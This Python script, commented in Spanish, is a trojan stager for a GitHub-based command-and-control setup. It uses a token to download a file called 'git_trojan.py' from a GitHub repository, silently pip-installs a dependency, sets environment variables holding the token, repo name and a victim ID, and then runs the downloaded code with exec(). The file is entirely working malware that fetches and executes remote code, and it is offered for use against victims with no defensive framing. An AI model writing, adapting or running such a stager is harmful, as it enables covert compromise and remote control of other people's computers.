#!/usr/bin/env python3
"""
Payload minimalista para C2 Github
Solo requiere Python estándar, descarga y ejecuta el trojan desde GitHub
"""

import urllib.request
import base64
import json
import os
import sys

# Configuración del payload - cambiar por tus valores
GITHUB_REPO = "weirdflexbutokz/c2c"  # Tu repositorio
GITHUB_TOKEN = "ghp_xxxxxxxxxxxxxxxxxxxx"  # Token con permisos de lectura
TROJAN_ID = "victim001"  # ID único para esta víctima

def download_from_github(filepath):
    """Descarga un archivo desde GitHub usando la API"""
    try:
        url = f"https://api.github.com/repos/{GITHUB_REPO}/contents/{filepath}"
        headers = {
            'Authorization': f'token {GITHUB_TOKEN}',
            'Accept': 'application/vnd.github.v3.raw'
        }
        
        req = urllib.request.Request(url, headers=headers)
        response = urllib.request.urlopen(req)
        
        if response.status == 200:
            return response.read().decode('utf-8')
        else:
            return None
            
    except Exception as e:
        print(f"Error downloading {filepath}: {e}")
        return None

def install_dependencies():
    """Instala dependencias necesarias usando pip"""
    dependencies = ['PyGithub']
    
    for dep in dependencies:
        try:
            __import__(dep.lower().replace('-', '_'))
            print(f"[*] {dep} already installed")
        except ImportError:
            print(f"[*] Installing {dep}...")
            os.system(f"{sys.executable} -m pip install {dep} --quiet")

def run_trojan():
    """Descarga y ejecuta el trojan principal"""
    try:
        print("[*] Downloading trojan...")
        trojan_code = download_from_github("git_trojan.py")
        
        if not trojan_code:
            print("[!] Failed to download trojan")
            return
        
        print("[*] Installing dependencies...")
        install_dependencies()
        
        # Configurar variables de entorno
        os.environ['GH_TOKEN'] = GITHUB_TOKEN
        os.environ['REPO_NAME'] = GITHUB_REPO
        os.environ['TROJAN_ID'] = TROJAN_ID
        
        print("[*] Starting trojan...")
        # Ejecutar el código del trojan
        exec(trojan_code)
        
    except Exception as e:
        print(f"[!] Error running trojan: {e}")

if __name__ == "__main__":
    print("[*] C2 Payload starting...")
    run_trojan()
